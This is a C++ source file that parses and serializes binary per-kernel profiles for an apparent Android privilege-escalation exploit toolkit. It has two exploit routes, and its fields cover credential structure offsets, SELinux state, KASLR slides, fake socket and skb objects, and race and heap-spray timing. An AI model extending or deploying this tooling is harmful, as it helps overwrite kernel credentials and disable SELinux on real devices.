#include "profile/binary.h"

#include "support/bytes.hpp"

#include <cstring>
#include <iterator>
#include <string_view>
#include <type_traits>

namespace lsprivilege::binary_profile {
    namespace {
        /* Reinterpret one transport member as the wire's raw 64-bit record.
         * Signed members use two's complement; unsigned use the exact bits. */
        template<typename T>
        constexpr uint64_t to_raw(T value) noexcept {
            if constexpr (std::is_signed_v<T>) {
                return static_cast<uint64_t>(static_cast<int64_t>(value));
            } else {
                return static_cast<uint64_t>(value);
            }
        }

        template<typename T>
        constexpr T from_raw(uint64_t raw) noexcept {
            if constexpr (std::is_signed_v<T>) {
                return static_cast<T>(static_cast<int64_t>(raw));
            } else {
                return static_cast<T>(raw);
            }
        }

        /* One typed read/write pair over the transport struct. `has` is the
         * presence predicate: a PLAIN field is always present, an OPT field is
         * present only when its std::optional holds a value. This makes a
         * provided 0 distinct from an omitted field. */
        struct Field {
            std::string_view key;
            bool (*has)(const profile::kernel_offsets &);
            uint64_t (*load)(const profile::kernel_offsets &);
            void (*store)(profile::kernel_offsets &, uint64_t);
        };

#define PLAIN(key, member)                                                       \
    {                                                                            \
        key, [](const profile::kernel_offsets &o) { (void)o; return true; },      \
                [](const profile::kernel_offsets &o) { return to_raw(o.member); },\
                [](profile::kernel_offsets &o, uint64_t r) {                    \
                    o.member = from_raw<decltype(o.member)>(r);                 \
                }                                                            \
    }
#define OPT(key, member)                                                         \
    {                                                                            \
        key, [](const profile::kernel_offsets &o) { return o.member.has_value(); },\
                [](const profile::kernel_offsets &o) {                          \
                    return o.member ? to_raw(*o.member) : uint64_t{0};          \
                },                                                           \
                [](profile::kernel_offsets &o, uint64_t r) {                    \
                    o.member = from_raw<                                           \
                        std::remove_reference_t<decltype(*o.member)>>(r);        \
                }                                                            \
    }

        constexpr Field kMeta[] = {
            PLAIN("kernel_major", meta.kernel_major),
            PLAIN("recommend_shizuku", meta.recommend_shizuku),
            PLAIN("fallback_route", meta.fallback_route),
            PLAIN("safe_mode", meta.safe_mode),
        };

        constexpr Field kTask[] = {
            PLAIN("prio", task.prio), PLAIN("normal_prio", task.normal_prio),
            PLAIN("sched_task_group", task.sched_task_group),
            PLAIN("pi_lock", task.pi_lock), PLAIN("pi_waiters", task.pi_waiters),
            PLAIN("pi_top_task", task.pi_top_task),
            PLAIN("pi_blocked_on", task.pi_blocked_on),
            PLAIN("pid", task.pid), PLAIN("tgid", task.tgid),
            PLAIN("atomic_flags", task.atomic_flags),
            PLAIN("real_cred", task.real_cred), PLAIN("cred", task.cred),
            PLAIN("comm", task.comm), PLAIN("tasks", task.tasks),
            PLAIN("seccomp", task.seccomp),
        };

        constexpr Field kCred[] = {
            PLAIN("copy_size", credential.copy_size),
            PLAIN("usage_offset", credential.usage_offset),
            PLAIN("usage_value", credential.usage_value),
            PLAIN("caps_offset", credential.caps_offset),
            PLAIN("caps_count", credential.caps_count),
            PLAIN("caps_value", credential.caps_value),
            PLAIN("ref_count", credential.ref_count),
            PLAIN("ref0_offset", credential.ref0_offset),
            PLAIN("ref1_offset", credential.ref1_offset),
            PLAIN("ref2_offset", credential.ref2_offset),
            PLAIN("ref3_offset", credential.ref3_offset),
            PLAIN("ref0_image", credential.ref0_image),
            PLAIN("ref1_image", credential.ref1_image),
            PLAIN("ref2_image", credential.ref2_image),
            PLAIN("ref3_image", credential.ref3_image),
        };

        constexpr Field kOffset[] = {
            PLAIN("init_task", offsets.init_task),
            PLAIN("init_cred", offsets.init_cred),
            PLAIN("empty_zero_page", offsets.empty_zero_page),
            PLAIN("root_task_group", offsets.root_task_group),
            PLAIN("selinux_enforcing", offsets.selinux_enforcing),
            PLAIN("selinux_blob_sizes", offsets.selinux_blob_sizes),
            PLAIN("security_hook_heads", offsets.security_hook_heads),
            PLAIN("slide_nfulnl_logger", offsets.slide_nfulnl_logger),
            PLAIN("slide_loggers_0_1", offsets.slide_loggers_0_1),
            PLAIN("slide_boot_id", offsets.slide_boot_id),
        };

        constexpr Field kKernel[] = {
            OPT("kernel_phys_load", misc.kernel_phys_load),
            OPT("kernel_phys_offset", misc.kernel_phys_offset),
            OPT("compact_waiter", misc.compact_waiter),
            OPT("kernelsnitch_collisions", misc.kernelsnitch_collisions),
            OPT("mm_struct_sz", misc.mm_struct_sz),
        };

        constexpr Field kExecCpus[] = {
            PLAIN("main", execution.recommended_main_cpu),
            PLAIN("consumer", execution.recommended_consumer_cpu),
        };

        constexpr Field kExecHeap[] = {
            PLAIN("prepare_max_attempts", execution.heap_prepare_max_attempts),
            PLAIN("prepare_timeout_ms", execution.heap_prepare_timeout_ms),
            PLAIN("kernelsnitch_timeout_ms",
                  execution.heap_kernelsnitch_timeout_ms),
        };

        constexpr Field kExecRace[] = {
            PLAIN("route_wait_ms", execution.race_route_wait_ms),
            PLAIN("route_done_timeout_ms", execution.race_route_done_timeout_ms),
            PLAIN("setup_settle_us", execution.race_setup_settle_us),
            PLAIN("state_poll_interval_us",
                  execution.race_state_poll_interval_us),
        };

        constexpr Field kExecStages[] = {
            PLAIN("w1_attempts", execution.w1_attempts),
            PLAIN("w1_settle_us", execution.w1_settle_us),
            PLAIN("w1_scratch_repair_attempts",
                  execution.w1_scratch_repair_attempts),
            PLAIN("w2_attempts", execution.w2_attempts),
            PLAIN("w2_settle_us", execution.w2_settle_us),
            PLAIN("w3_chain_rounds", execution.w3_chain_rounds),
            PLAIN("w3_attempts", execution.w3_attempts),
            PLAIN("w3_settle_us", execution.w3_settle_us),
        };

        constexpr Field kExecHandoff[] = {
            PLAIN("pre_dispatch_settle_ms",
                  execution.handoff_pre_dispatch_settle_ms),
            PLAIN("module_poll_attempts",
                  execution.handoff_module_poll_attempts),
            PLAIN("module_poll_interval_ms",
                  execution.handoff_module_poll_interval_ms),
            PLAIN("enforce_poll_attempts",
                  execution.handoff_enforce_poll_attempts),
            PLAIN("enforce_poll_interval_ms",
                  execution.handoff_enforce_poll_interval_ms),
        };

        constexpr Field kExecConsumer[] = {
            PLAIN("max_calls", execution.select_consumer_max_calls),
            PLAIN("burst_calls", execution.select_consumer_burst_calls),
        };

        constexpr Field kRouteDirtyFrag[] = {
            PLAIN("vendor_target_index", dirty_frag.vendor_target_index),
            PLAIN("hook_target_index", dirty_frag.hook_target_index),
            PLAIN("patch_retry_limit", dirty_frag.patch_retry_limit),
            PLAIN("patch_retry_delay_us", dirty_frag.patch_retry_delay_us),
            PLAIN("marker_timeout_ms", dirty_frag.marker_timeout_ms),
            PLAIN("trigger_delay_us", dirty_frag.trigger_delay_us),
            PLAIN("soft_reboot", dirty_frag.soft_reboot),
            PLAIN("disable_modules", dirty_frag.disable_modules),
        };

        constexpr Field kRouteUar143466[] = {
            PLAIN("sock_rfree_jt", uar143466.sock_rfree_jt),
            PLAIN("sock_wfree_jt", uar143466.sock_wfree_jt),
            PLAIN("selinux_state", uar143466.selinux_state),
            PLAIN("init_task", uar143466.init_task),
            PLAIN("prepare_creds", uar143466.prepare_creds),
            PLAIN("prepare_creds_callsite_off",
                  uar143466.prepare_creds_callsite_off),
            PLAIN("kaslr_align", uar143466.kaslr_align),
            PLAIN("kaslr_max_slide", uar143466.kaslr_max_slide),
            PLAIN("direct_map_base", uar143466.direct_map_base),
            PLAIN("page_offset", uar143466.page_offset),
            PLAIN("base_mask", uar143466.base_mask),
            PLAIN("memstart_align", uar143466.memstart_align),
            PLAIN("event_inet_sock_set_state",
                  uar143466.event_inet_sock_set_state),
            PLAIN("event_kmem_cache_alloc", uar143466.event_kmem_cache_alloc),
            PLAIN("event_mm_page_alloc", uar143466.event_mm_page_alloc),
            PLAIN("task_tasks", uar143466.task_tasks),
            PLAIN("task_tasks_prev", uar143466.task_tasks_prev),
            PLAIN("task_cred", uar143466.task_cred),
            PLAIN("cred_uid", uar143466.cred_uid),
            PLAIN("cred_gid", uar143466.cred_gid),
            PLAIN("cred_euid", uar143466.cred_euid),
            PLAIN("cred_egid", uar143466.cred_egid),
            PLAIN("cred_fsuid", uar143466.cred_fsuid),
            PLAIN("cred_fsgid", uar143466.cred_fsgid),
            PLAIN("cred_cap_prm", uar143466.cred_cap_prm),
            PLAIN("cred_cap_eff", uar143466.cred_cap_eff),
            PLAIN("sock_rmem_alloc", uar143466.sock_rmem_alloc),
            PLAIN("sock_sk_prot", uar143466.sock_sk_prot),
            PLAIN("sock_sk_forward_alloc", uar143466.sock_sk_forward_alloc),
            PLAIN("sock_sk_wmem_alloc", uar143466.sock_sk_wmem_alloc),
            PLAIN("proto_memory_allocated", uar143466.proto_memory_allocated),
            PLAIN("skb_sk", uar143466.skb_sk),
            PLAIN("skb_destructor", uar143466.skb_destructor),
            PLAIN("skb_truesize", uar143466.skb_truesize),
            PLAIN("skb_users", uar143466.skb_users),
            PLAIN("skb_head", uar143466.skb_head),
            PLAIN("skb_end", uar143466.skb_end),
            PLAIN("skb_cloned", uar143466.skb_cloned),
            PLAIN("skb_active_extensions", uar143466.skb_active_extensions),
            PLAIN("skb_fclone_ref", uar143466.skb_fclone_ref),
            PLAIN("skb_shinfo_dataref", uar143466.skb_shinfo_dataref),
            PLAIN("ipv6_pinfo_acl", uar143466.ipv6_pinfo_acl),
            PLAIN("ipv6_pinfo_opt", uar143466.ipv6_pinfo_opt),
            PLAIN("ipv6_pinfo_pktoptions", uar143466.ipv6_pinfo_pktoptions),
            PLAIN("ipv6_pinfo_rxpmtu", uar143466.ipv6_pinfo_rxpmtu),
            PLAIN("tcpv6_object_bytes", uar143466.tcpv6_object_bytes),
            PLAIN("tcpv6_objects_per_slab", uar143466.tcpv6_objects_per_slab),
            PLAIN("off_tcp6_pinfo", uar143466.off_tcp6_pinfo),
            PLAIN("tcpv6_req_bytes", uar143466.tcpv6_req_bytes),
            PLAIN("uds_order", uar143466.uds_order),
            PLAIN("uds_gfp", uar143466.uds_gfp),
            PLAIN("uds_header_len", uar143466.uds_header_len),
            PLAIN("fake_skb", uar143466.fake_skb),
            PLAIN("fake_shinfo", uar143466.fake_shinfo),
            PLAIN("fake_sock", uar143466.fake_sock),
            PLAIN("fake_proto", uar143466.fake_proto),
            PLAIN("fake_dummy", uar143466.fake_dummy),
        };

        struct Section {
            std::string_view name;
            const Field *fields;
            size_t count;
        };

        constexpr Section kSections[] = {
            {"meta", kMeta, std::size(kMeta)},
            {"task_struct", kTask, std::size(kTask)},
            {"cred", kCred, std::size(kCred)},
            {"offset", kOffset, std::size(kOffset)},
            {"kernel", kKernel, std::size(kKernel)},
            {"execution.recommended_cpus", kExecCpus, std::size(kExecCpus)},
            {"execution.heap", kExecHeap, std::size(kExecHeap)},
            {"execution.race", kExecRace, std::size(kExecRace)},
            {"execution.stages", kExecStages, std::size(kExecStages)},
            {"execution.handoff", kExecHandoff, std::size(kExecHandoff)},
            {"execution.consumer", kExecConsumer, std::size(kExecConsumer)},
            {"route.dirty_frag", kRouteDirtyFrag, std::size(kRouteDirtyFrag)},
            {"route.cve_2026_143466", kRouteUar143466,
             std::size(kRouteUar143466)},
        };
#undef PLAIN
#undef OPT

        const size_t kHeaderSize = 16;

        std::string_view route_section_name(uint8_t route) {
            switch (route) {
                case profile::kRouteDirtyFrag:
                    return "route.dirty_frag";
                case profile::kRouteCve2026_143466:
                    return "route.cve_2026_143466";
                default:
                    return {};
            }
        }

        size_t present_count(const Section &section,
                             const profile::kernel_offsets &in) {
            size_t n = 0;
            for (size_t i = 0; i < section.count; i++) {
                if (section.fields[i].has(in)) n++;
            }
            return n;
        }

        int32_t parse_v2(std::string_view document, profile::kernel_offsets *out,
                         char *release_buf, size_t release_buf_cap,
                         component_ids *ids) {
            const auto *bytes = reinterpret_cast<const uint8_t *>(document.data());
            const auto *end = bytes + document.size();
            if (document.size() < kHeaderSize) return -1;
            if (support::read_le_bytes(bytes, 4) != kMagic) return -1;
            if (support::read_le_bytes(bytes + 4, 2) != kVersion) return -1;
            const uint16_t frontend = static_cast<uint16_t>(support::read_le_bytes(bytes + 6, 2));
            const uint16_t backend = static_cast<uint16_t>(support::read_le_bytes(bytes + 8, 2));
            const uint16_t middleware = static_cast<uint16_t>(support::read_le_bytes(bytes + 10, 2));
            if (!frontend_known(frontend) || !backend_known(backend)) return -1;
            if (middleware > 0xff) return -1;
            const size_t release_length = static_cast<size_t>(support::read_le_bytes(bytes + 12, 2));
            if (kHeaderSize + release_length > document.size()) return -1;
            if (release_length + 1 > release_buf_cap) return -1;
            memcpy(release_buf, bytes + kHeaderSize, release_length);
            release_buf[release_length] = '\0';

            *out = profile::kernel_offsets{};
            out->uname_r = release_buf;
            out->route = static_cast<uint8_t>(middleware & 0xff);
            /* The route is profile-controlled and must match the selected
             * exploit backend (unknown/missing routes are rejected). */
            if (backend == kBackendDirtyFrag) {
                if (out->route != profile::kRouteDirtyFrag) return -1;
            } else if (backend == kBackendCve2026143466) {
                if (out->route != profile::kRouteCve2026_143466) return -1;
            } else {
                return -1;
            }

            const uint8_t *p = bytes + kHeaderSize + release_length;
            if (p + 2 > end) return -1;
            size_t sections = static_cast<size_t>(support::read_le_bytes(p, 2));
            p += 2;
            for (size_t s = 0; s < sections; s++) {
                if (p + 1 > end) return -1;
                const size_t name_len = *p++;
                if (p + name_len + 4 > end) return -1;
                const std::string_view name(reinterpret_cast<const char *>(p),
                                            name_len);
                p += name_len;
                const size_t entries = static_cast<size_t>(support::read_le_bytes(p, 4));
                p += 4;
                const Section *section = nullptr;
                /* A route/backend section only applies to the document's own
                 * route/backend; foreign sections are ignored (never silently
                 * merged). */
                if (!name.starts_with("route.") ||
                    name == route_section_name(out->route)) {
                    for (const Section &candidate: kSections) {
                        if (candidate.name == name) {
                            section = &candidate;
                            break;
                        }
                    }
                }
                for (size_t e = 0; e < entries; e++) {
                    if (p + 1 > end) return -1;
                    const size_t key_len = *p++;
                    if (p + key_len + 8 > end) return -1;
                    const std::string_view key(reinterpret_cast<const char *>(p),
                                               key_len);
                    const uint64_t raw = support::read_le_bytes(p + key_len, 8);
                    p += key_len + 8;
                    if (!section) continue;
                    for (size_t i = 0; i < section->count; i++) {
                        if (section->fields[i].key == key) {
                            section->fields[i].store(*out, raw);
                            break;
                        }
                    }
                }
            }
            if (ids) *ids = {frontend, backend, middleware};
            return 0;
        }
    } // namespace

    int32_t parse(std::string_view document, profile::kernel_offsets *out,
                  char *release_buf, size_t release_buf_cap, component_ids *ids) {
        if (!out || !release_buf || document.size() < kHeaderSize) return -1;
        return parse_v2(document, out, release_buf, release_buf_cap, ids);
    }

    int32_t serialize(const profile::kernel_offsets *in, char *buffer,
                      size_t capacity) {
        if (!in || !buffer || !in->uname_r) return -1;
        if (in->route != profile::kRouteDirtyFrag &&
            in->route != profile::kRouteCve2026_143466) return -1;
        const size_t release_length = strlen(in->uname_r);
        if (release_length > 0xffff) return -1;

        const Section *emitted[std::size(kSections)];
        size_t emitted_count = 0;
        size_t total = kHeaderSize + release_length + 2;
        for (const Section &section: kSections) {
            if (section.name.starts_with("route.") &&
                section.name != route_section_name(in->route)) {
                continue;
            }
            const size_t n = present_count(section, *in);
            if (n == 0) continue;
            emitted[emitted_count++] = &section;
            total += 1 + section.name.size() + 4;
            for (size_t i = 0; i < section.count; i++) {
                if (!section.fields[i].has(*in)) continue;
                total += 1 + section.fields[i].key.size() + 8;
            }
        }
        if (total > capacity) return -1;

        auto *bytes = reinterpret_cast<uint8_t *>(buffer);
        memset(bytes, 0, kHeaderSize);
        support::write_le_bytes(bytes, kMagic, 4);
        support::write_le_bytes(bytes + 4, kVersion, 2);
        support::write_le_bytes(bytes + 6, kFrontendDirect, 2);
        support::write_le_bytes(bytes + 8,
                                in->route == profile::kRouteDirtyFrag
                                    ? kBackendDirtyFrag
                                    : kBackendCve2026143466,
                                2);
        support::write_le_bytes(bytes + 10, in->route, 2);
        support::write_le_bytes(bytes + 12, release_length, 2);
        memcpy(bytes + kHeaderSize, in->uname_r, release_length);

        uint8_t *p = bytes + kHeaderSize + release_length;
        support::write_le_bytes(p, emitted_count, 2);
        p += 2;
        for (size_t s = 0; s < emitted_count; s++) {
            const Section &section = *emitted[s];
            *p++ = static_cast<uint8_t>(section.name.size());
            memcpy(p, section.name.data(), section.name.size());
            p += section.name.size();
            support::write_le_bytes(p, present_count(section, *in), 4);
            p += 4;
            for (size_t i = 0; i < section.count; i++) {
                const Field &field = section.fields[i];
                if (!field.has(*in)) continue;
                *p++ = static_cast<uint8_t>(field.key.size());
                memcpy(p, field.key.data(), field.key.size());
                p += field.key.size();
                support::write_le_bytes(p, field.load(*in), 8);
                p += 8;
            }
        }
        return static_cast<int32_t>(p - bytes);
    }
} // namespace lsprivilege::binary_profile
